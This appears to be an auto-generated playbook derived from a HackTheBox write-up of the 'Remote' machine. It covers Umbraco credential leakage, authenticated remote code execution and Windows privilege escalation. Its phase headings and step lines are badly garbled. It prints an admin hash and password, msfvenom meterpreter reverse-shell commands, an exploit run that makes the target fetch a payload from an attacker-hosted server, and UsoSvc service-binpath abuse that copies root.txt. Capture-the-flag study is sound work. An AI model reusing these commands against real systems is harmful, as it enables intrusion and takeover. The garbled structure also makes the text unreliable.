# Remote - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-055784D796F4415A`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Remote/remote-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Remote/remote-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Remote - Write-up.

## Concept

Reproduce the documented solution for Remote - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Remote - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2020-08-21
- Then we can find a file leaking the Umbraco admin credentials:
- :
- extension is disallowed:

## Tools

nmap, wget, python, strings, file

## Phases

### analysis: 2020-08-21

, → → ,

**Expected:** |
100005 1,2,3
2049/udp6 mountd
|
100021 1,2,3,4
2049/tcp
nlockmgr
|
100021 1,2,3,4
2049/tcp6 nlockmgr
|
100021 1,2,3,4
2049/udp
nlockmgr
|
100021 1,2,3,4
2049/udp6 nlockmgr
|
100024 1
2049/tcp
status
|
100024 1
2049/tcp6 status
|
100024 1
2049/udp
status
|_ 100024 1
2049/udp6 status
135/tcp open msrpc
Microsoft Windows RPC
139/tcp open netbios-ssn
Microsoft Windows netbios-ssn
445/tcp open microsoft-ds?
2049/tcp open mountd
1-3 (RPC #100005)
5985/tcp open wsman
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
...
TCP/IP fingerprint:
OS:SCAN(V=7.80%E=4%D=3/26%OT=21%CT=1%CU=31453%PV=Y%DS=2%DC=T%G=Y%TM=5E7D326
OS:0%P=x86_64-unknown-linux-gnu)SEQ(SP=104%GCD=1%ISR=108%TI=I%CI=I%II=I%SS=
OS:S%TS=U)SEQ(SP=100%GCD=1%ISR=106%CI=I%II=I%TS=U)OPS(O1=M54DNW8NNS%O2=M54D
OS:NW8NNS%O3=M54DNW8%O4=M54DNW8NNS%O5=M54DNW8NNS%O6=M54DNNS)WIN(W1=FFFF%W2=
OS:FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70)ECN(R=Y%DF=Y%T=80%W=FFFF%O=M54DNW8N
OS:NS%CC=Y%Q=)T1(R=Y%DF=Y%T=80%S=O%A=S+%F=AS%RD=0%Q=)T2(R=Y%DF=Y%T=80%W=0%S
OS:=Z%A=S%F=AR%O=%RD=0%Q=)T3(R=Y%DF=Y%T=80%W=0%S=Z%A=O%F=AR%O=%RD=0%Q=)T4(R
OS:=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=
O

### analysis: Then we can find a file leaking the Umbraco admin credentials:

, → , →

**Expected:** $ strings App_Data/Umbraco.sdf | grep admin@htb
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-
USfeb1a998-d3bf-406a-b30b-e269d7abdf50
...
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-
US82756c26-4321-4d27-b429-1b5c7c4f882f

### analysis: :

→ ,

**Expected:** $ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=9999 -f aspx >
shell.aspx

### analysis: extension is disallowed:

, →

**Expected:** $ cat dossier/Config/umbracoSettings.config| grep disallowedUploadFiles
ashx,aspx,ascx,config,cshtml,vbhtml,asmx,air,axd,swf,xml,xhtml,html,htm,svg,php,htaccess

### exploitation: We can look for an Umbraco exploit to get a RCE:

, → , → , → , → → , → , → , → ,

**Expected:** $ searchsploit umbraco
--------------------------------------------------------------------------------------------
----------------------------------------
...
Exploit Title
|
Path
...
|
(/usr/share/exploitdb/)
...
--------------------------------------------------------------------------------------------
----------------------------------------
...
Umbraco CMS 7.12.4 - (Authenticated) Remote Code Execution
|
exploits/aspx/webapps/46153.py
...
Umbraco CMS - Remote Command Execution (Metasploit)
|
exploits/windows/webapps/19671.rb
...
Umbraco CMS SeoChecker Plugin 1.9.2 - Cross-Site Scripting
|
exploits/php/webapps/44988.txt
...
--------------------------------------------------------------------------------------------
----------------------------------------
...
Shellcodes: No Result

### exploitation: exploit to get a powershell shell, upload the reverse shell, and gain shell access:

, → → , , → , →

**Expected:** $ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=9999 -f exe >
reverse.exe
...
$ python -m http.server --bind {target_ip} 8080
$ python exploit.py -u admin@htb.local -p baconandcheese -i 'http://{target_ip}' -c
powershell.exe -a '-NoProfile -Command ls'
...
Directory: C:\windows\system32\inetsrv
...
Mode
LastWriteTime
Length Name
----
-------------
------ ----
d-----
2/19/2020
3:11 PM
Config
d-----
2/19/2020
3:11 PM
en
d-----
2/19/2020
3:11 PM
en-US
...
...
$ python exploit.py -u admin@htb.local -p baconandcheese -i 'http://{target_ip}' -c
powershell.exe -a '-NoProfile -Command wget http://{target_ip}:8080/reverse.exe -OutFile
...
C:/Users/Public/noraj.exe'

### analysis: .

, →

**Expected:** sc config UsoSvc binpath= "cmd.exe /c copy C:\\Users\\Administrator\\Desktop\\root.txt
C:\\windows\\system32\\noraj.txt &"
...
sc config UsoSvc binpath= "cmd.exe /c copy del C:\\windows\\system32\\noraj.txt &"
C:\windows\system32\inetsrv>type C:\windows\system32\noraj.txt
9421fa1e9e59dd1a93d10a7efd87b5c2
...
sc config UsoSvc binpath= "cmd.exe /c del C:\\windows\\system32\\noraj.txt &"

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Remote/remote-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Remote/remote-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
